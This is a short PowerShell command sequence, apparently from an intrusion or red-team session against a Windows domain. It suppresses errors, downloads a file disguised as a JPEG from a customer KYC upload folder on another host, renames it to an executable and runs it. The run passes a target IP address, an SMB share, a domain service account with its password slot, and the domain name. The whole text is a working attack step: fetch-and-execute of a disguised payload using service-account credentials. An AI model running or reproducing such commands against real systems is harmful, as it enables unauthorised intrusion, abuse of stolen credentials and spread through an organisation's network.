$ErrorActionPreference='SilentlyContinue'
New-Item -ItemType Directory -Force C:\artx | Out-Null
curl.exe -s -o C:\artx\pp.jpg http://10.10.1.20/uploads/kyc/CUS-777777/pp.jpg
copy C:\artx\pp.jpg C:\artx\pp.exe /y | Out-Null
"size=" + (Get-Item C:\artx\pp.exe).Length
& C:\artx\pp.exe 10.10.1.10 '\\10.10.1.20\artx' 'MIZAN\svc_settle' '<svc_settle password>' 'corp.mizanchain.com' 2>&1 | Out-String
"exit=$LASTEXITCODE"